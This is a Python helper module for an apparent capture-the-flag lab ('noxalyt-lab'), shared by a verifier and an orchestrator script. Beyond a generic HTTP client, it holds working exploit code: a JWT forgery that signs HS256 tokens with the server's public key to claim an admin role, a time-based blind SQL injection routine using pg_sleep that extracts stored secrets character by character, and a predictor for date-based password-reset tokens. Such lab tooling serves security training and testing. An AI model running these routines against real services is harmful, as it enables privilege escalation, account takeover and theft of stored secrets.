"""Shared HTTP and exploit helpers for verify.py and orchestrate-atac.py."""

import base64
import hashlib
import hmac
import http.client
import json
import os
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from datetime import datetime, timezone

ACCOUNTS = {
    "team-a": "team-a-lab-only",
    "team-b": "team-b-lab-only",
    "support": "support-lab-only",
    "helpdesk": "helpdesk-lab-only",
    "admin": "admin-lab-only",
}

FLAG_RE = re.compile(r"flag\{[^}]+\}")


@dataclass
class HttpResult:
    status: int
    body: str
    headers: dict
    request_id: str | None
    elapsed: float
    url: str
    history: list = field(default_factory=list)


class Browser:
    def __init__(self, base=None, user_agent="noxalyt-lab-client"):
        self.base = (base or os.environ.get("WEB_BASE") or "http://127.0.0.1:8080").rstrip("/")
        self.user_agent = user_agent
        self.cookies = {}
        self.csrf = None
        self.request_ids = []
        self.username = None

    def _raw(self, method, url, body=None, headers=None, timeout=20):
        parsed = urllib.parse.urlsplit(url)
        conn_cls = http.client.HTTPSConnection if parsed.scheme == "https" else http.client.HTTPConnection
        conn = conn_cls(parsed.hostname, parsed.port or (443 if parsed.scheme == "https" else 80), timeout=timeout)
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        hdrs = {"User-Agent": self.user_agent, "Connection": "close"}
        if self.cookies:
            hdrs["Cookie"] = "; ".join(f"{key}={value}" for key, value in self.cookies.items())
        if headers:
            hdrs.update(headers)
        started = time.perf_counter()
        try:
            conn.request(method, path, body=body, headers=hdrs)
            response = conn.getresponse()
            raw = response.read()
            elapsed = time.perf_counter() - started
            result_headers = {}
            set_cookies = []
            for name, value in response.getheaders():
                result_headers[name.lower()] = value
                if name.lower() == "set-cookie":
                    set_cookies.append(value)
            for cookie in set_cookies:
                pair = cookie.split(";", 1)[0]
                if "=" in pair:
                    key, value = pair.split("=", 1)
                    self.cookies[key.strip()] = value.strip()
            request_id = result_headers.get("x-request-id")
            if request_id:
                self.request_ids.append(request_id)
            text = raw.decode("utf-8", errors="replace")
            match = re.search(r'name="csrf" value="([^"]+)"', text)
            if match:
                self.csrf = match.group(1)
            return HttpResult(
                status=response.status,
                body=text,
                headers=result_headers,
                request_id=request_id,
                elapsed=elapsed,
                url=url,
            )
        finally:
            conn.close()

    def request(self, method, path, data=None, headers=None, json_body=None, timeout=20, follow=True):
        if path.startswith("http://") or path.startswith("https://"):
            url = path
        else:
            url = self.base + path
        body = None
        hdrs = dict(headers or {})
        if json_body is not None:
            body = json.dumps(json_body).encode()
            hdrs.setdefault("Content-Type", "application/json")
        elif data is not None:
            body = urllib.parse.urlencode(data).encode()
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        history = []
        result = None
        for _ in range(6):
            result = self._raw(method, url, body=body, headers=hdrs, timeout=timeout)
            history.append(
                {"method": method, "url": url, "status": result.status, "request_id": result.request_id}
            )
            if not follow or result.status not in (301, 302, 303, 307, 308):
                break
            location = result.headers.get("location")
            if not location:
                break
            url = urllib.parse.urljoin(url, location)
            if result.status in (301, 302, 303):
                method = "GET"
                body = None
                hdrs = {"User-Agent": self.user_agent}
            else:
                hdrs = {"User-Agent": self.user_agent, **{k: v for k, v in hdrs.items() if k.lower() != "content-type"}}
        if result is not None:
            result.history = history
        return result

    def get(self, path, headers=None, timeout=20):
        return self.request("GET", path, headers=headers, timeout=timeout)

    def post(self, path, headers=None, timeout=20, **fields):
        if self.csrf and "csrf" not in fields:
            fields["csrf"] = self.csrf
        return self.request("POST", path, data=fields, headers=headers, timeout=timeout)

    def post_no_csrf(self, path, **fields):
        return self.request("POST", path, data=fields)

    def post_json(self, path, payload, headers=None, timeout=20):
        return self.request("POST", path, json_body=payload, headers=headers, timeout=timeout)

    def get_json(self, path, headers=None, timeout=20):
        result = self.get(path, headers=headers, timeout=timeout)
        try:
            result.json = json.loads(result.body)
        except ValueError:
            result.json = None
        return result

    def login(self, username, password=None):
        password = password or ACCOUNTS[username]
        self.get("/login")
        result = self.post("/login", username=username, password=password)
        self.username = username
        return result

    def api_login(self, username, password=None):
        password = password or ACCOUNTS[username]
        result = self.post_json("/api/login", {"username": username, "password": password})
        data = json.loads(result.body)
        return data["token"], result


def extract_flag(text):
    match = FLAG_RE.search(text or "")
    return match.group(0) if match else None


def b64url(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_hs256(public_pem, claims, kid):
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing = f"{b64url(json.dumps(header, separators=(',', ':')).encode())}." \
              f"{b64url(json.dumps(claims, separators=(',', ':')).encode())}"
    signature = hmac.new(public_pem.encode(), signing.encode(), hashlib.sha256).digest()
    return signing + "." + b64url(signature)


def api_config(browser):
    result = browser.get_json("/api/config")
    return result.json


def public_key(browser):
    return browser.get("/api/public-key").body


def admin_claims(username="team-a"):
    now = int(time.time())
    return {
        "sub": username,
        "role": "admin",
        "iss": "noxalyt-lab",
        "aud": "noxalyt-api",
        "iat": now,
        "exp": now + 3600,
        "jti": os.urandom(8).hex(),
    }


def timing_payload(condition, sleep=0.25):
    return (
        "' AND (SELECT 1 FROM pg_sleep(CASE WHEN "
        f"{condition} THEN {sleep} ELSE 0 END)) IS NOT NULL --"
    )


def blind_condition(secret_name, position, comparison, value):
    return (
        f"(SELECT ascii(substring(value FROM {position} FOR 1)) "
        f"FROM secrets WHERE name='{secret_name}') {comparison} {value}"
    )


def search_timing(browser, payload, timeout=20):
    started = time.perf_counter()
    result = browser.get("/search?" + urllib.parse.urlencode({"q": payload}), timeout=timeout)
    elapsed = time.perf_counter() - started
    return result, elapsed


def blind_extract(browser, secret_name="catalog_flag", sleep=0.25, timeout=20, max_length=64):
    baseline_times = []
    for _ in range(3):
        result, elapsed = search_timing(browser, "no-such-product", timeout=timeout)
        if result.status != 200:
            raise RuntimeError(f"baseline search failed with {result.status}")
        baseline_times.append(elapsed)
    baseline = sorted(baseline_times)[1]
    threshold = baseline + sleep * 0.5
    flag = ""
    for position in range(1, max_length + 1):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            payload = timing_payload(blind_condition(secret_name, position, ">", mid), sleep=sleep)
            result, elapsed = search_timing(browser, payload, timeout=timeout)
            if result.status != 200:
                raise RuntimeError(f"blind search failed with {result.status}")
            if elapsed > threshold:
                low = mid + 1
            else:
                high = mid
        flag += chr(low)
        if flag.endswith("}") and len(flag) > 5:
            break
    return flag, baseline, threshold


def reset_token(username, when=None):
    day = (when or datetime.now(timezone.utc)).date().isoformat()
    return hashlib.sha256(f"{username}:{day}".encode()).hexdigest()[:16]
